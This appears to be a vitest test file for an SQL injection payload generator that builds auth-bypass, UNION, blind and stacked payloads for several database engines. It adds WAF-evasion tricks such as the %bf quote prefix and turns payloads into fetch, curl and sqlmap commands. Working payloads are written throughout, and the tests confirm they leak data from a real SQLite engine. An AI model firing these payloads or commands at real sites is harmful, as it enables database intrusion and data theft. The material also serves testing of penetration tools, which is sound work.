import initSqlJs from 'sql.js';
import { describe, expect, it } from 'vitest';
import {
  applyWaf,
  buildPayloads,
  cheatsheet,
  curlCommand,
  fetchSnippet,
  guessContext,
  sqlmapCommand,
  type Dbms,
  type Target,
  type Technique,
  urlEncodePayload,
  type Waf,
} from './_sqli-data';

const noWaf: Waf = { comment: '--', urlEncode: false, randomCase: false, bfPrefix: false };

describe('sqli data', () => {
  it('1. POST + auth bypass MySQL → correct fetch / curl / sqlmap', () => {
    const t: Target = { url: 'https://site.tld/login.php', param: 'username', method: 'POST' };
    const raw = buildPayloads('auth-bypass', 'mysql').find((p) =>
      p.value.includes('COMMENT'),
    )!.value;
    const payload = applyWaf(raw, noWaf);
    expect(payload).toContain('-- '); // comment terminator injected

    const f = fetchSnippet(t, payload, noWaf);
    expect(f).toContain('"POST"');
    expect(f).toContain('username=');
    expect(f).toContain('application/x-www-form-urlencoded');

    const c = curlCommand(t, payload, noWaf);
    expect(c).toContain('--data-urlencode');
    expect(c).toContain('username=');

    const s = sqlmapCommand(t, 'auth-bypass', 'mysql', noWaf);
    expect(s).toContain('--data');
    expect(s).toContain('--dbms=MySQL');
    expect(s).toMatch(/-p 'username'/);
  });

  it('2. UNION PostgreSQL → right column count and syntax', () => {
    const ps = buildPayloads('union', 'postgresql', 4);
    const union = ps.find((p) => p.value.includes('UNION SELECT NULL'))!.value;
    expect(union.match(/NULL/g)!.length).toBe(4); // exactly 4 columns
    const ver = ps.find((p) => p.value.includes('version()'))!.value;
    expect(ver).toContain('UNION SELECT version()');
    const order = ps.find((p) => p.value.includes('ORDER BY'))!.value;
    expect(order).toContain('ORDER BY 4');
  });

  it('3. time-blind MSSQL → correct WAITFOR payload', () => {
    const ps = buildPayloads('time-blind', 'mssql');
    expect(ps.some((p) => p.value.includes("WAITFOR DELAY '0:0:5'"))).toBe(true);
  });

  it('4. %bf prefix + # comment are injected into the output', () => {
    const waf: Waf = { comment: '#', urlEncode: true, randomCase: false, bfPrefix: true };
    const raw = buildPayloads('auth-bypass', 'mysql').find((p) =>
      p.value.includes('COMMENT'),
    )!.value;
    const payload = applyWaf(raw, waf);
    expect(payload).toContain('#'); // hash comment, not --
    expect(payload).not.toContain('-- ');
    const enc = urlEncodePayload(payload, waf);
    expect(enc).toContain('%bf%27'); // multibyte quote bypass
    expect(enc).toContain('%23'); // the # is url-encoded
    // and it surfaces in the fetch snippet
    const t: Target = { url: 'https://site.tld/p', param: 'id', method: 'GET' };
    expect(fetchSnippet(t, payload, waf)).toContain('%bf%27');
  });

  it('5. pasted context → coherent injection type + DBMS + params', () => {
    const pasted =
      '<form action="/search.php" method="POST">\n' +
      '<input name="q" value="">\n</form>\n' +
      'Warning: You have an error in your SQL syntax near ... (MySQLSyntaxErrorException)';
    const g = guessContext(pasted);
    expect(g.dbms).toBe('mysql');
    expect(g.method).toBe('POST');
    expect(g.params).toContain('q');
    expect(g.techniques).toContain('auth-bypass');
  });

  it('randomCase is deterministic (no RNG) and keeps it runnable', () => {
    const waf: Waf = { comment: '--', urlEncode: false, randomCase: true, bfPrefix: false };
    const raw = buildPayloads('union', 'mysql', 2).find((p) => p.value.includes('UNION'))!.value;
    expect(applyWaf(raw, waf)).toBe(applyWaf(raw, waf)); // same twice
  });

  it('error-based without a primitive degrades gracefully (SQLite)', () => {
    const ps = buildPayloads('error-based', 'sqlite');
    expect(ps[0]!.value).toContain('boolean- or time-blind');
  });
});

/** Every payload of a technique, as the tool prints it. */
const printed = (tech: Technique, dbms: Dbms, waf: Waf = noWaf): string[] =>
  buildPayloads(tech, dbms, 3).map((p) => applyWaf(p.value, waf));

describe('payloads against a real engine (SQLite, through sql.js)', () => {
  // The vulnerable query of the target: only the engine decides whether a payload works.
  const inject = async (payload: string): Promise<unknown[][]> => {
    const SQL = await initSqlJs();
    const db = new SQL.Database();
    db.run(
      "CREATE TABLE users(id int, name text, pass text); INSERT INTO users VALUES(1,'admin','x')",
    );
    // The payloads that need an existing value start with 1: the player puts one there.
    const value = payload.replace(/^1'/, "admin'");
    const res = db.exec(`SELECT id,name,pass FROM users WHERE name='${value}' AND pass='no'`);
    db.close();
    return res[0]?.values ?? [];
  };

  for (const waf of [
    noWaf,
    { ...noWaf, randomCase: true },
    { ...noWaf, comment: '/**/', randomCase: true } as Waf,
  ]) {
    it(`leaks and distinguishes true from false (${waf.comment}, case ${waf.randomCase})`, async () => {
      const [, nulls, version, table] = printed('union', 'sqlite', waf);
      expect(await inject(nulls!)).toEqual([[null, null, null]]);
      expect(String((await inject(version!))[0]![0])).toMatch(/^3\.\d+/);
      expect((await inject(table!))[0]![0]).toBe('users');
      const [yes, no, guess] = printed('boolean-blind', 'sqlite', waf);
      expect(await inject(yes!)).toHaveLength(1);
      expect(await inject(no!)).toHaveLength(0);
      expect(await inject(guess!)).toHaveLength(1);
      for (const p of printed('time-blind', 'sqlite', waf)) {
        // A shorter blob: the point here is that the expression parses.
        await expect(inject(p.replace('1000000000', '10'))).resolves.toBeDefined();
      }
    });
  }
});

describe('dialect rules (run on MySQL 9.7 and PostgreSQL 16; sqlmap payloads and vendor docs else)', () => {
  const all = (d: Dbms) =>
    (['union', 'boolean-blind', 'time-blind', 'error-based', 'stacked'] as Technique[]).flatMap(
      (t) => printed(t, d),
    );

  it('never uses LIMIT where it does not exist', () => {
    for (const d of ['mssql', 'oracle'] as Dbms[])
      expect(all(d).join('\n')).not.toMatch(/\bLIMIT\b/);
    expect(all('mssql').join('\n')).toContain('SELECT TOP 1 name');
    expect(all('oracle').join('\n')).toContain('FROM user_tables WHERE rownum=1');
  });

  it('MSSQL: WAITFOR is a statement of its own', () => {
    expect(printed('time-blind', 'mssql')).toEqual([
      "1' ; WAITFOR DELAY '0:0:5' -- ",
      "1' ; IF(1=1) WAITFOR DELAY '0:0:5' -- ",
      "1' ; IF(SUBSTRING((SELECT @@version),1,1)='M') WAITFOR DELAY '0:0:5' -- ",
    ]);
  });

  it('PostgreSQL: pg_sleep (void) is never the condition itself', () => {
    expect(printed('time-blind', 'postgresql').slice(0, 2)).toEqual([
      "1' AND 1=(SELECT 1 FROM pg_sleep(5)) -- ",
      "1' AND 1=(SELECT 1 FROM pg_sleep(CASE WHEN 1=1 THEN 5 ELSE 0 END)) -- ",
    ]);
  });

  it('Oracle: every UNION selects from dual, the sleep is compared, names are upper case', () => {
    for (const p of printed('union', 'oracle').filter((v) => v.includes('UNION'))) {
      expect(p).toMatch(/ FROM dual -- $/);
    }
    for (const p of printed('time-blind', 'oracle')) expect(p).toMatch(/ AND 1=/);
    expect(cheatsheet('oracle').some((r) => r.snippet.includes("table_name='USERS'"))).toBe(true);
  });

  it('strictly typed engines get the leak in every column position', () => {
    for (const d of ['postgresql', 'mssql', 'oracle'] as Dbms[]) {
      const leaks = printed('union', d).filter((v) => /version/i.test(v));
      expect(leaks).toHaveLength(3);
      expect(leaks[1]).toMatch(/UNION SELECT NULL,[^,]/);
    }
  });

  it('puts no note inside the payload', () => {
    for (const d of ['mysql', 'sqlite', 'oracle'] as Dbms[]) {
      for (const p of printed('stacked', d)) expect(p).toMatch(/ -- $/);
    }
  });
});

describe('commands deliver the payload intact', () => {
  const t: Target = { url: 'https://site.tld/item.php?id=1&cat=2#top', param: 'id', method: 'GET' };
  /** Runs the snippet and catches the request it makes. */
  const sent = (snippet: string): { url: string; body: string } => {
    let got = { url: '', body: '' };
    const spy = (url: string, init: { body?: string }) => {
      got = { url, body: init.body ?? '' };
      return new Promise(() => {});
    };
    new Function('fetch', snippet)(spy);
    return got;
  };

  // What a browser really sends: it strips a trailing space and cuts at "#".
  for (const payload of ["admin' -- ", "' OR 1=1 #", 'a%27&b=1+1']) {
    for (const urlEncode of [false, true]) {
      it(`fetch GET ${JSON.stringify(payload)} (URL-encode ${urlEncode})`, () => {
        const u = new URL(sent(fetchSnippet(t, payload, { ...noWaf, urlEncode })).url);
        expect(u.searchParams.getAll('id')).toEqual([payload]);
        expect(u.searchParams.get('cat')).toBe('2');
      });
    }
  }

  it('fetch POST keeps the payload in one parameter', () => {
    const f = fetchSnippet({ ...t, method: 'POST' }, "' OR 1=1 && 'a'='a", noWaf);
    expect([...new URLSearchParams(sent(f).body)]).toEqual([['id', "' OR 1=1 && 'a'='a"]]);
  });

  it('curl keeps the other parameters and carries the %bf byte', () => {
    const plain = curlCommand(t, 'x', noWaf);
    expect(plain).toContain("curl -s -G \\\n  'https://site.tld/item.php?cat=2' \\\n");
    expect(plain).toContain("--data-urlencode 'id=x'");
    const bf = curlCommand(t, "' OR 1=1 -- ", { ...noWaf, bfPrefix: true });
    expect(bf).toContain("--data-raw 'id=%bf%27%20OR");
  });

  it('sqlmap: no unquoted space in --dbms, no second "?"', () => {
    const s = sqlmapCommand(t, 'union', 'mssql', noWaf);
    expect(s).toContain('--dbms=MSSQL --technique=U');
    expect(s).toContain("-u 'https://site.tld/item.php?cat=2&id=1'");
  });
});

describe('guessContext on what the placeholder promises', () => {
  it('a bare URL with parameters', () => {
    expect(guessContext('https://site.tld/item.php?id=3&cat=2').params).toEqual(['id', 'cat']);
  });

  it('a pasted POST request, not its headers or cookies', () => {
    const g = guessContext(
      'POST /login.php?next=1 HTTP/1.1\r\nHost: site.tld\r\nCookie: PHPSESSID=abc\r\n\r\nuser=bob&pass=x',
    );
    expect(g.method).toBe('POST');
    expect(g.params).toEqual(['next', 'user', 'pass']);
  });

  it('form fields only: a meta name is not a parameter', () => {
    const g = guessContext('<meta name="viewport"><form name="f"><input type=text name=q></form>');
    expect(g.params).toEqual(['q']);
  });
});
